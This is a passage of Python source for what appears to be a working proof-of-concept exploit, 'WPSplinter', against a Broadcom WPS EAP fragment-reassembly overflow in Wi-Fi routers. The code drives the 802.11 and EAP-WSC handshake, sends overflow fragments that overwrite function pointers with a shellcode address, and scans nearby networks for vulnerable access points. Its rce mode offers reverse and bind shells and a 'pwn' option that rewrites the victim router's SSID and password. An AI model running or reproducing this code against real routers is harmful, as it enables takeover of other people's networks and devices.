            f"{len(frag1_payload)} bytes"))

        frag2_size = t.frag2_size
        frag2_payload = bytearray(b"\x41" * frag2_size)
        struct.pack_into(">I", frag2_payload,
                         t.frag1_size + t.overflow_a0_off, t.fake_struct_addr)
        struct.pack_into(">I", frag2_payload,
                         t.frag1_size + t.overflow_func_off, t.sc_addr)
        struct.pack_into(">I", frag2_payload,
                         t.frag1_size + t.overflow_tick_off, t.sc_addr)
        control_offsets = {t.overflow_a0_off, t.overflow_func_off,
                          t.overflow_tick_off}
        for off in t.zero_fill_offsets:
            if t.frag1_size + off + 4 <= frag2_size and off not in control_offsets:
                overlaps = False
                for ctrl in control_offsets:
                    if not (off + 4 <= ctrl or off >= ctrl + 4):
                        overlaps = True
                        break
                if not overlaps:
                    struct.pack_into(">I", frag2_payload,
                                    t.frag1_size + off, 0x00000000)
        frag2 = build_eap_wsc_fragment(
            identifier=eap_id, opcode=WSC_MSG,
            flags=0, payload=bytes(frag2_payload),
        )
        fragments.append((frag2,
            f"Fragment 2: LAST, RCE overflow, {frag2_size} bytes "
            f"($a0->0x{t.fake_struct_addr:08x}, func->0x{t.sc_addr:08x}, "
            f"tick->0x{t.sc_addr:08x})"))

        return fragments

    def _send_and_sniff(self, send_pkt, lfilter, timeout=5, count=0):
        """Send-then-sniff on a single socket. Avoids the gap between sendp()
        closing its socket and sniff() opening a new one (~1-4ms, enough to
        miss fast AP replies)."""
        sock = conf.L2socket(iface=self.interface)
        try:
            if send_pkt is not None:
                sock.send(send_pkt)
            return sniff(opened_socket=sock, timeout=timeout,
                         lfilter=lfilter, count=count)
        finally:
            sock.close()

    def _send_and_sniff_eap(self, send_pkt, timeout=5, expect_code=None,
                             expect_wsc=None):
        """Like _sniff_eap(), but sends send_pkt first on the same socket
        it then listens on. Pass send_pkt=None to just listen."""
        my_mac = self.src_mac.lower()
        target = self.target_bssid.lower()

        def is_eap_for_us(pkt):
            d = get_dot11(pkt)
            if not d:
                return False
            if not d.addr1 or d.addr1.lower() != my_mac:
                return False
            if not d.addr2 or d.addr2.lower() != target:
                return False
            eap = parse_eap_from_frame(pkt)
            if not eap:
                return False
            if expect_code and eap["code"] != expect_code:
                return False
            if expect_wsc is not None and eap["wsc_opcode"] != expect_wsc:
                return False
            return True

        pkts = self._send_and_sniff(send_pkt, is_eap_for_us,
                                     timeout=timeout, count=1)
        if pkts:
            return parse_eap_from_frame(pkts[0])
        return None

    def _sniff_eap(self, timeout=5, expect_code=None, expect_wsc=None):
        """Sniff for an EAP frame from the AP directed at us, without
        sending anything first. See _send_and_sniff_eap()."""
        return self._send_and_sniff_eap(None, timeout=timeout,
            expect_code=expect_code, expect_wsc=expect_wsc)

    def _run_check(self, quiet=False):
        """Core WPS vulnerability check against self.target_bssid/channel.
        Returns: 'VULNERABLE', 'NOT_VULN', 'WPS_BUSY', or 'ERROR: <reason>'
        Shared by --mode check and --mode analyze."""
        if not HAS_SCAPY:
            return "NOT_VULN"
        conf.iface = self.interface
        my_mac = self.src_mac.lower()

        def _log(msg):
            if not quiet:
                self.log(msg)

        self.set_channel(self.channel)

        if not getattr(self, 'essid', None):
            probe = RadioTap() / Dot11(
                type=0, subtype=4, addr1=self.target_bssid,
                addr2=self.src_mac, addr3=self.target_bssid
            ) / Dot11ProbeReq() / Dot11Elt(ID=0, info=b"") / \
                Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16")
            probes = self._send_and_sniff(probe,
                lambda p: (get_dot11(p) is not None
                    and get_dot11(p).addr3 is not None
                    and get_dot11(p).addr3.lower() ==
                        self.target_bssid.lower()
                    and (p.haslayer(Dot11ProbeResp)
                         or p.haslayer(Dot11Beacon))),
                timeout=3, count=3)
            for pp in probes:
                elt = pp[Dot11Elt] if pp.haslayer(Dot11Elt) else None
                while elt:
                    if elt.ID == 0 and elt.info:
                        self.essid = elt.info.decode(errors='ignore')
                        break
                    elt = (elt.payload
                           if elt.payload
                              and isinstance(elt.payload, Dot11Elt)
                           else None)
                if getattr(self, 'essid', None):
                    break

        auth = RadioTap() / Dot11(
            type=0, subtype=11, addr1=self.target_bssid,
            addr2=self.src_mac, addr3=self.target_bssid
        ) / Dot11Auth(algo=0, seqnum=1, status=0)

        def _auth_filter(p):
            if not p.haslayer(Dot11Auth):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1
                    and d.addr1.lower() == my_mac
                    and d.addr2
                    and d.addr2.lower() == self.target_bssid.lower())

        auth_reply = self._send_and_wait(auth, match_filter=_auth_filter)
        if auth_reply is None:
            return "ERROR: No Auth"
        _log("Authentication OK")

        essid_bytes = getattr(self, 'essid', '') or ''
        if isinstance(essid_bytes, str):
            essid_bytes = essid_bytes.encode()
        wps_assoc_ie = (
            b"\x00\x50\xf2\x04" +
            build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
            build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +
            build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +
            build_wps_tlv(0x103C, b"\x01") +
            build_wps_tlv(0x1049,
                          b"\x00\x06\x00\x37\x2A\x00\x01\x20")
        )
        assoc = RadioTap() / Dot11(
            type=0, subtype=0, addr1=self.target_bssid,
            addr2=self.src_mac, addr3=self.target_bssid
        ) / Dot11AssoReq(cap=0x0431, listen_interval=3) / \
            Dot11Elt(ID=0, info=essid_bytes) / \
            Dot11Elt(ID=1,
                     info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_assoc_ie)

        def _assoc_filter(p):
            if not p.haslayer(Dot11AssoResp):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1
                    and d.addr1.lower() == my_mac)

        assoc_reply = self._send_and_wait(assoc, match_filter=_assoc_filter)
        if assoc_reply is None:
            return "ERROR: No Assoc"
        status = assoc_reply[Dot11AssoResp].status
        if status != 0:
            return "ERROR: Assoc reject"
        _log("Association OK")

        time.sleep(0.3)

        eapol_start = RadioTap() / Dot11(
            type=2, subtype=0, addr1=self.target_bssid,
            addr2=self.src_mac, addr3=self.target_bssid,
            FCfield="to_DS"
        ) / LLC(dsap=0xaa, ssap=0xaa, ctrl=3) / \
            SNAP(OUI=0, code=0x888e) / \
            Raw(load=struct.pack(">BBH", 1, 1, 0))

        eap_req = None
        for attempt in range(5):
            eap_req = self._send_and_sniff_eap(eapol_start, timeout=3,
                                      expect_code=EAP_CODE_REQUEST)
            if eap_req:
                break
            time.sleep(0.5)

        if not eap_req:
            target_lower = self.target_bssid.lower()

            def _any_from_ap(p):
                d = get_dot11(p)
                if d is None:
                    return False
                return ((d.addr1 and d.addr1.lower() == my_mac) or
                        (d.addr2 and d.addr2.lower() == target_lower))

            debug_pkts = self._send_and_sniff(eapol_start, _any_from_ap,
                                               timeout=5)
            if debug_pkts:
                for dp in debug_pkts[:10]:
                    eap_check = parse_eap_from_frame(dp)
                    if (eap_check
                            and eap_check["code"] == EAP_CODE_REQUEST):
                        eap_req = eap_check
                        break

        if not eap_req:
            self._send_deauth()
            return "WPS_BUSY"
        _log("EAP Identity exchange started")

        identity_str = b"WFA-SimpleConfig-Enrollee-1-0"

        def _identity_pkt(eid):
            resp = struct.pack(">BBH", EAP_CODE_RESPONSE, eid,
                               5 + len(identity_str))
            resp += bytes([EAP_TYPE_IDENTITY]) + identity_str
            return build_802_11_data(self.src_mac, self.target_bssid,
                self.target_bssid, build_eapol_frame(resp))

        last_id = eap_req["id"]
        wsc_start = None
        deadline = time.time() + 10
        while time.time() < deadline:
            rem = max(0.1, deadline - time.time())
            eap = self._send_and_sniff_eap(_identity_pkt(last_id),
                                  timeout=min(2.0, rem),
                                  expect_code=EAP_CODE_REQUEST)
            if not eap:
                continue
            if eap.get("wsc_opcode") == WSC_Start:
                wsc_start = eap
                break
            if eap.get("type") == EAP_TYPE_IDENTITY:
                last_id = eap["id"]

        if not wsc_start:
            self._send_deauth()
            return "WPS_BUSY"
        _log("WSC session established")

        frag1_payload = self._build_wsc_m1_payload(1024)
        check_id = wsc_start["id"] + 1
        frag = build_eap_wsc_fragment(
            identifier=check_id, opcode=WSC_MSG,
            flags=WPS_FLAG_MF | WPS_FLAG_LF,
            payload=frag1_payload, declared_length=0xFFFF,
        )
        frag_pkt = build_802_11_data(self.src_mac, self.target_bssid,
            self.target_bssid, build_eapol_frame(frag))

        frag_ack = self._send_and_sniff_eap(frag_pkt, timeout=5,
            expect_code=EAP_CODE_REQUEST, expect_wsc=WSC_FRAG_ACK)

        if frag_ack:
            last_frag = build_eap_wsc_fragment(
                identifier=frag_ack["id"],
                opcode=WSC_MSG, flags=0,
                payload=b"\x00" * 16,
            )
            last_frag_pkt = build_802_11_data(self.src_mac, self.target_bssid,
                self.target_bssid, build_eapol_frame(last_frag))
            self._send_and_sniff_eap(last_frag_pkt, timeout=1)
            self._send_deauth()
            return "VULNERABLE"

        eap_any = self._sniff_eap(timeout=3,
            expect_code=EAP_CODE_REQUEST)
        self._send_deauth()
        if eap_any:
            return "VULNERABLE"
        return "NOT_VULN"

    def run_live(self):
        """
        Execute the exploit live. Proper EAP-WSC state machine:
          Auth → Assoc → wait EAP-Req/Identity → EAP-Resp/Identity
          → wait WSC_Start → send fragments (waiting FRAG_ACK each)
        """
        if not HAS_SCAPY:
            print("[!] scapy required")
            return False

        conf.iface = self.interface
        my_mac = self.src_mac.lower()

        # Resolve target: scan if BSSID unknown or channel missing
        if not self.target_bssid or self.channel is None:
            bssid, ch, essid = self.scan_for_target(ssid=self.target_ssid)
            if not bssid:
                self.log("FAIL: AP not found")
                return False
            if not self.target_bssid:
                self.target_bssid = bssid
            self.set_channel(ch)
            if essid:
                self.essid = essid
        else:
            self.set_channel(self.channel)

        # Check mode: delegate to shared _run_check()
        if self.mode == "check":
            result = self._run_check(quiet=False)
            if result == "VULNERABLE":
                print()
                print("  [+] VULNERABLE")
                print("      FRAG_ACK received for declared_len=0xFFFF")
                print("      Bounds check bypass confirmed (no crash)")
                print()
                return True
            elif result == "WPS_BUSY":
                return "wps_busy"
            else:
                print()
                print(f"  [-] NOT VULNERABLE ({result})")
                print()
                return False

        # --- Step 0: Probe Request with WPS IE ---
        wps_probe_ie = (
            b"\x00\x50\xf2\x04" +
            build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
            build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +  # Config Methods: PBC+Display+Label
            build_wps_tlv(0x103C, b"\x01") +  # Request Type: Enrollee, Open 802.1X
            build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +  # Device Password ID: Default PIN
            build_wps_tlv(0x1047, os.urandom(16)) +  # UUID-E
            build_wps_tlv(0x1049, b"\x00\x06\x00\x37\x2A\x00\x01\x20")  # WFA Ext: Version2=0x20
        )
        probe = RadioTap() / \
            Dot11(type=0, subtype=4, addr1="ff:ff:ff:ff:ff:ff",
                  addr2=self.src_mac, addr3="ff:ff:ff:ff:ff:ff") / \
            Dot11ProbeReq() / \
            Dot11Elt(ID=0, info=b"") / \
            Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_probe_ie)

        def _probe_resp_filter(p):
            if not p.haslayer(Dot11ProbeResp):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1 and d.addr1.lower() == my_mac
                    and d.addr2 and d.addr2.lower() == self.target_bssid.lower())

        probe_reply = self._send_and_wait(probe, match_filter=_probe_resp_filter,
                                           retries=5)
        if probe_reply is None:
            # Also try a directed probe
            probe_dir = RadioTap() / \
                Dot11(type=0, subtype=4, addr1=self.target_bssid,
                      addr2=self.src_mac, addr3=self.target_bssid) / \
                Dot11ProbeReq() / \
                Dot11Elt(ID=0, info=b"") / \
                Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
                Dot11Elt(ID=221, info=wps_probe_ie)
            probe_reply = self._send_and_wait(probe_dir,
                match_filter=_probe_resp_filter, retries=3)
        if probe_reply is not None:
            elt = (probe_reply[Dot11Elt]
                   if probe_reply.haslayer(Dot11Elt) else None)
            while elt:
                if elt.ID == 0:
                    self.essid = elt.info.decode(errors='ignore')
                    self.log(f"ESSID: {self.essid}")
                    break
                elt = (elt.payload
                       if elt.payload and isinstance(elt.payload, Dot11Elt)
                       else None)

        time.sleep(0.2)

        # --- Step 1: 802.11 Authentication ---
        auth = RadioTap() / \
            Dot11(type=0, subtype=11, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11Auth(algo=0, seqnum=1, status=0)

        def _auth_filter(p):
            if not p.haslayer(Dot11Auth):
                return False
            d = get_dot11(p)
            return (d is not None and d.addr1 and d.addr1.lower() == my_mac
                    and d.addr2 and d.addr2.lower() == self.target_bssid.lower())
        auth_reply = self._send_and_wait(auth, match_filter=_auth_filter)
        if auth_reply is None:
            self.log("FAIL: No authentication response from AP")
            return False
        self.log("Authentication OK")

        # --- Step 2: Association with WPS IE ---
        wps_assoc_ie = (
            b"\x00\x50\xf2\x04" +
            build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
            build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +  # Config Methods: PBC+Display+Label
            build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +  # Device Password ID: Default PIN
            build_wps_tlv(0x103C, b"\x01") +  # Request Type: Enrollee, Open 802.1X
            build_wps_tlv(0x1049, b"\x00\x06\x00\x37\x2A\x00\x01\x20")  # WFA Ext: Version2=0x20
        )
        assoc = RadioTap() / \
            Dot11(type=0, subtype=0, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11AssoReq(cap=0x0431, listen_interval=3) / \
            Dot11Elt(ID=0, info=self.essid.encode() if hasattr(self, 'essid') else b"vulnerable") / \
            Dot11Elt(ID=1, info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
            Dot11Elt(ID=221, info=wps_assoc_ie)

        def _assoc_filter(p):
            if not p.haslayer(Dot11AssoResp):
                return False
            d = get_dot11(p)
            return d is not None and d.addr1 and d.addr1.lower() == my_mac
        assoc_resp = self._send_and_wait(assoc, match_filter=_assoc_filter)
        if assoc_resp is None:
            self.log("FAIL: No Association Response")
            return False
        if assoc_resp.haslayer(Dot11AssoResp):
            status = assoc_resp[Dot11AssoResp].status
            if status != 0:
                self.log(f"FAIL: Association rejected (status={status})")
                return False
        self.log("Association OK")

        time.sleep(0.3)

        # --- Step 2b: Send EAPOL-Start to trigger EAP from AP ---
        eapol_start = RadioTap() / \
            Dot11(type=2, subtype=0, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid,
                  FCfield="to_DS") / \
            LLC(dsap=0xaa, ssap=0xaa, ctrl=3) / \
            SNAP(OUI=0, code=0x888e) / \
            Raw(load=struct.pack(">BBH", 1, 1, 0))  # EAPOL v1 type=Start len=0

        eap_req = None
        for attempt in range(5):
            eap_req = self._send_and_sniff_eap(eapol_start, timeout=3,
                expect_code=EAP_CODE_REQUEST)
            if eap_req:
                break
            time.sleep(0.5)

        # --- Step 3: Wait for EAP-Request/Identity from AP ---
        if not eap_req:
            target_lower = self.target_bssid.lower()
            def _any_from_ap(p):
                d = get_dot11(p)
                if d is None:
                    return False
                return ((d.addr1 and d.addr1.lower() == my_mac) or
                        (d.addr2 and d.addr2.lower() == target_lower))
            debug_pkts = self._send_and_sniff(eapol_start, _any_from_ap,
                                               timeout=5)
            if debug_pkts:
                for dp in debug_pkts[:10]:
                    eap_check = parse_eap_from_frame(dp)
                    if eap_check and eap_check["code"] == EAP_CODE_REQUEST:
                        eap_req = eap_check
                        break

        if not eap_req:
            self._send_deauth()
            self.log("WPS session not available (slot may be locked)")
            return "wps_busy"
        self.log("EAP Identity exchange started")

        # --- Step 4-5: Identity exchange + WSC_Start ---
        identity_str = b"WFA-SimpleConfig-Enrollee-1-0"

        def _identity_pkt(eid):
            resp = struct.pack(">BBH", EAP_CODE_RESPONSE, eid,
                               5 + len(identity_str))
            resp += bytes([EAP_TYPE_IDENTITY]) + identity_str
            return build_802_11_data(self.src_mac, self.target_bssid,
                self.target_bssid, build_eapol_frame(resp))

        last_id = eap_req["id"]
        wsc_start = None
        deadline = time.time() + 10
        while time.time() < deadline:
            remaining = max(0.1, deadline - time.time())
            eap = self._send_and_sniff_eap(_identity_pkt(last_id),
                                  timeout=min(2.0, remaining),
                                  expect_code=EAP_CODE_REQUEST)
            if not eap:
                continue
            if eap.get("wsc_opcode") == WSC_Start:
                wsc_start = eap
                break
            if eap.get("type") == EAP_TYPE_IDENTITY:
                last_id = eap["id"]

        if not wsc_start:
            self._send_deauth()
            self.log("WPS session not available (no WSC_Start)")
            return "wps_busy"
        self.log("WSC session established")

        # --- Step 6: Send fragments ---
        fragments = self.build_overflow_fragments(start_eap_id=wsc_start["id"])
        current_eap_id = wsc_start["id"]

        for i, (eap_data, desc) in enumerate(fragments):
            eap_data = bytearray(eap_data)
            eap_data[1] = current_eap_id
            eap_data = bytes(eap_data)

            eapol = build_eapol_frame(eap_data)
            frame = build_802_11_data(self.src_mac, self.target_bssid,
                                      self.target_bssid, eapol)

            is_last = (i == len(fragments) - 1)
            if not is_last:
                frag_ack = self._send_and_sniff_eap(frame, timeout=5,
                    expect_code=EAP_CODE_REQUEST, expect_wsc=WSC_FRAG_ACK)
                if frag_ack:
                    current_eap_id = frag_ack["id"]
                else:
                    eap_any = self._sniff_eap(timeout=3,
                        expect_code=EAP_CODE_REQUEST)
                    if eap_any:
                        current_eap_id = eap_any["id"]
                    else:
                        self.log("WARNING: No FRAG_ACK (AP may have crashed)")
                        break
            else:
                sendp(frame, iface=self.interface, verbose=0)

        # --- Step 7: Mode-specific post-fragment action ---
        if self.mode == "rce":
            self.log("Sending overflow + trigger frames ...")
            time.sleep(0.5)

            for attempt in range(5):
                trigger_eap = build_eap_wsc_fragment(
                    identifier=current_eap_id + attempt + 1,
                    opcode=WSC_MSG,
                    flags=0,
                    payload=b"\x00" * 16,
                )
                trigger_frame = build_802_11_data(
                    self.src_mac, self.target_bssid,
                    self.target_bssid,
                    build_eapol_frame(trigger_eap))
                sendp(trigger_frame, iface=self.interface, verbose=0)
                time.sleep(0.1)
            time.sleep(1)

            reauth = RadioTap() / \
                Dot11(type=0, subtype=11, addr1=self.target_bssid,
                      addr2=self.src_mac, addr3=self.target_bssid) / \
                Dot11Auth(algo=0, seqnum=1, status=0)
            def _reauth_filter(p):
                if not p.haslayer(Dot11Auth):
                    return False
                d = get_dot11(p)
                return (d is not None and d.addr1
                        and d.addr1.lower() == my_mac
                        and d.addr2
                        and d.addr2.lower() == self.target_bssid.lower())
            reauth_reply = self._send_and_wait(reauth,
                match_filter=_reauth_filter, retries=3)
            if reauth_reply is not None:
                reassoc = RadioTap() / \
                    Dot11(type=0, subtype=0, addr1=self.target_bssid,
                          addr2=self.src_mac, addr3=self.target_bssid) / \
                    Dot11AssoReq(cap=0x0431, listen_interval=3) / \
                    Dot11Elt(ID=0, info=self.essid.encode() if hasattr(self, 'essid') else b"vulnerable") / \
                    Dot11Elt(ID=1,
                             info=b"\x02\x04\x0b\x16\x0c\x12\x18\x24") / \
                    Dot11Elt(ID=221, info=(
                        b"\x00\x50\xf2\x04" +
                        build_wps_tlv(WPS_ATTR_VERSION, b"\x10") +
                        build_wps_tlv(0x1008, struct.pack(">H", 0x008c)) +
                        build_wps_tlv(0x100E, struct.pack(">H", 0x0000)) +
                        build_wps_tlv(0x103C, b"\x01") +
                        build_wps_tlv(0x1049,
                                      b"\x00\x06\x00\x37\x2A\x00\x01\x20")
                    ))
                def _reassoc_filter(p):
                    if not p.haslayer(Dot11AssoResp):
                        return False
                    d = get_dot11(p)
                    return (d is not None and d.addr1
                            and d.addr1.lower() == my_mac)
                self._send_and_wait(reassoc, match_filter=_reassoc_filter,
                                     retries=3)
                # ignore assoc result - try trigger anyway

            time.sleep(0.3)

            # Phase 3: Send EAP triggers after re-association
            for attempt in range(5):
                trigger_eap = build_eap_wsc_fragment(
                    identifier=current_eap_id + attempt + 10,
                    opcode=WSC_MSG,
                    flags=0,
                    payload=b"\x00" * 16,
                )
                trigger_frame = build_802_11_data(
                    self.src_mac, self.target_bssid,
                    self.target_bssid,
                    build_eapol_frame(trigger_eap))
                sendp(trigger_frame, iface=self.interface, verbose=0)
                time.sleep(0.1)

            # Also try EAP-Response/Identity (different EAP type path)
            for attempt in range(3):
                ident_eap = struct.pack(">BBH",
                    EAP_CODE_RESPONSE,
                    current_eap_id + attempt + 20, 5)
                ident_eap += bytes([EAP_TYPE_IDENTITY])
                ident_frame = build_802_11_data(
                    self.src_mac, self.target_bssid,
                    self.target_bssid,
                    build_eapol_frame(ident_eap))
                sendp(ident_frame, iface=self.interface, verbose=0)
                time.sleep(0.1)

            print()
            print("  [+] PAYLOAD DELIVERED")
            print("      Overflow + trigger frames sent")
            print("      Shellcode should be executing on target")
            print()
            time.sleep(2)
            return True

        return False


    def run_analyze(self, scan_time=2):
        """Scan all nearby networks and check each WPS-enabled AP."""
        if not HAS_SCAPY:
            print("[!] scapy required")
            return

        conf.iface = self.interface
        networks = self.scan_all_networks(scan_time=scan_time)
        if not networks:
            print("[!] No networks found")
            return

        total = len(networks)
        wps_count = sum(1 for n in networks if n["wps"])
        print(f"[*] Found {total} networks ({wps_count} with WPS)\n")

        hdr = (f"  {'#':<7}{'ESSID':<30} {'BSSID':<19} "
               f"{'CH':>2}  {'Crypto':<10} {'WPS':<5} {'WPSplinter'}")
        print(hdr)
        print(f"  {'─' * (len(hdr) - 2)}")

        sorted_nets = sorted(
            networks,
            key=lambda x: (not x["wps"], x["channel"], x["essid"]))

        results = []
        for idx, net in enumerate(sorted_nets, 1):
            num = f"{idx}/{total}"
            essid = net["essid"][:29]
            wps_str = "Yes" if net["wps"] else "No"

            if net["wps"]:
                self.target_bssid = net["bssid"].lower()
                self.channel = net["channel"]
                self.src_mac = self._random_mac()
                self.essid = net["essid"]
                status = self._run_check(quiet=True)
            else:
                status = "--"

            print(f"  {num:<7}{essid:<30} {net['bssid']:<19} "
                  f"{net['channel']:>2}  {net['crypto']:<10} "
                  f"{wps_str:<5} {status}")
            results.append({**net, "status": status})

        print(f"  {'─' * (len(hdr) - 2)}")
        #vuln = sum(1 for r in results if r["status"] == "VULNERABLE")
        #if vuln:
        #    print(f"\n  [!] {vuln} VULNERABLE network(s) found\n")
        #else:
        #    print(f"\n  [*] No vulnerable networks found\n")


# ============================================================
# Main
# ============================================================

def main():
    parser = argparse.ArgumentParser(
        description="WPSplinter PoC - Broadcom WPS EAP Reassembly Overflow",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Modes:
  analyze  Scan all nearby networks and check each WPS-enabled AP
  check    Verify vulnerability without crashing (sends one fragment)
  rce      Remote code execution (default payload: creates /tmp/wpspwn)

RCE payloads (--mode rce):
  (default)                   Create /tmp/wpspwn on target
  --lhost IP --lport PORT     Reverse shell back to attacker
  --bindport PORT             Bind shell on target (you connect to it)

Examples:
  %(prog)s -i wlan0mon --mode analyze
  %(prog)s -i wlan0mon -s vulnerable --mode check
  %(prog)s -i wlan0mon -b CC:ED:DC:90:9F:05 --mode rce --bindport 31337
  %(prog)s -i wlan0mon -b CC:ED:DC:90:9F:05 --mode rce --lhost 10.0.0.1 --lport 4444
        """
    )
    parser.add_argument("--bssid", "-b", default=None,
                        help="Target AP BSSID (or use --ssid to scan)")
    parser.add_argument("--ssid", "-s", default=None,
                        help="Target AP ESSID (scans channels 1-13 to find it)")
    parser.add_argument("--interface", "-i", required=True,
                        help="Monitor-mode interface (e.g. wlan0mon)")
    parser.add_argument("--mode", choices=["analyze", "check", "rce"],
                        default="check")
    parser.add_argument("--lhost", default=None,
                        help="RCE: reverse shell connect-back IP")
    parser.add_argument("--lport", type=int, default=None,
                        help="RCE: reverse shell connect-back port")
    parser.add_argument("--bindport", type=int, default=None,
                        help="RCE: bind shell on target (listen on PORT)")
    parser.add_argument("--pwn", action="store_true",
                        help="RCE: auto-change the target's Wi-Fi SSID + password "
                             "and reload the auth daemons, with NO shell/callback "
                             "needed (fire-and-forget demo). Values from "
                             "--pwn-ssid/--pwn-psk.")
    parser.add_argument("--pwn-ssid", default="pwned",
                        help="SSID to set with --pwn (no spaces). Default: pwned")
    parser.add_argument("--pwn-psk", default="12345678",
                        help="Wi-Fi password to set with --pwn (>= 8 chars, no spaces). "
                             "Default: 12345678. Applied live via nvram set+commit "
                             "(verified: clients join with the new key immediately).")
    parser.add_argument("--target", "-t", choices=list(TARGETS.keys()),
                        default="mitrastar_gpt2541gnac",
                        help="Firmware offset profile to use (default: "
                             "mitrastar_gpt2541gnac, the only verified one). "
                             "--mode check/analyze ignore this; --mode rce "
                             "refuses to run on an incomplete profile.")

    args = parser.parse_args()

    if args.mode != "analyze" and not args.bssid and not args.ssid:
        parser.error("--bssid (-b) or --ssid (-s) is required "
                     "(except for --mode analyze)")

    if args.mode == "rce":
        missing = TARGETS[args.target].missing_for_rce()
        if missing:
            print(f"[!] Target profile '{args.target}' is not ready for "
                  f"--mode rce. Missing:")
            for m in missing:
                print(f"      - {m}")
            print("    See recon/recipe.md for how to find these on your "
                  "own firmware. Refusing to send anything -- a wrong "
                  "overwrite target just crashes the daemon with no "
                  "execution, which is the exact problem reworking these "
                  "offsets is meant to fix.")
            sys.exit(1)

    if args.mode == "analyze":
        exploit = WPSplinterExploit(
            interface=args.interface,
            mode="check",
            target=args.target,
        )
        exploit.run_analyze()
        return

    shellcode = None
    aux_blob = None
    aux_payload_off = 0x206
    if args.mode == "rce":
        if args.pwn:
            t = TARGETS[args.target]
            cmd = build_pwn_command(args.pwn_ssid, args.pwn_psk)
            if args.bindport:
                shellcode, aux_blob, aux_payload_off = build_pwn_bindshell_shellcode(
                    t, cmd, args.bindport, aux_payload_off)
            else:
                shellcode, aux_blob, aux_payload_off = build_cmd_exec_shellcode(
                    t, cmd, aux_payload_off)
            if aux_payload_off + len(aux_blob) > t.type_field_payload_off:
                print(f"[!] --pwn command blob is {len(aux_blob)}B at "
                      f"0x{aux_payload_off:x}; it must end before the mode field "
                      f"0x{t.type_field_payload_off:x}. Shorten SSID/PSK/command.")
                sys.exit(1)
            if args.bindport:
                print(f"[*] Payload:  AUTO-PWN + BIND SHELL  "
                      f"SSID='{args.pwn_ssid}'  PSK='{args.pwn_psk}'  "
                      f"port={args.bindport}")
                print(f"    fork(): child changes Wi-Fi + exits, parent waits on "
                      f"port {args.bindport} (bind shell)")
                print(f"    After firing: join '{args.pwn_ssid}' network, "
                      f"then:  nc 192.168.1.1 {args.bindport}")
            else:
                print(f"[*] Payload:  AUTO-PWN  SSID='{args.pwn_ssid}'  PSK='{args.pwn_psk}'")
                print(f"    execve /bin/sh -c; {len(aux_blob)}B cmd blob @ payload "
                      f"0x{aux_payload_off:x} (no shell/callback needed)")
        elif args.lhost and args.lport:
            shellcode = build_revshell_shellcode(args.lhost, args.lport)
            print(f"[*] Payload:  Reverse shell -> {args.lhost}:{args.lport}")
        elif args.lhost or args.lport:
            print("[!] --lhost and --lport must both be specified")
            sys.exit(1)
        elif args.bindport:
            shellcode = build_bindshell_shellcode(args.bindport)
            print(f"[*] Payload:  Bind shell on port {args.bindport}")
        else:
            shellcode = SHELLCODE_CREATEFILE
            print("[*] Payload:  Create file (/tmp/wpspwn)")

    exploit = WPSplinterExploit(
        interface=args.interface,
        target_bssid=args.bssid,
        target_ssid=args.ssid,
        mode=args.mode,
        shellcode=shellcode,
        target=args.target,
        aux_blob=aux_blob,
        aux_payload_off=aux_payload_off,
    )

    # AP lockdown clears after ~60s; 75s gives margin. Keep src_mac fixed
    # across retries — rotating MACs re-triggers the overlap detector.
    WPS_RETRY_WAIT = 75
    WPS_MAX_RETRIES = 3

    result = exploit.run_live()

    if result == "wps_busy":
        for retry in range(1, WPS_MAX_RETRIES + 1):
            print(f"[*] WPS session locked, waiting {WPS_RETRY_WAIT}s "
                  f"before retry ({retry}/{WPS_MAX_RETRIES}) ...")
            time.sleep(WPS_RETRY_WAIT)
            result = exploit.run_live()
            if result != "wps_busy":
                break


if __name__ == "__main__":
    main()
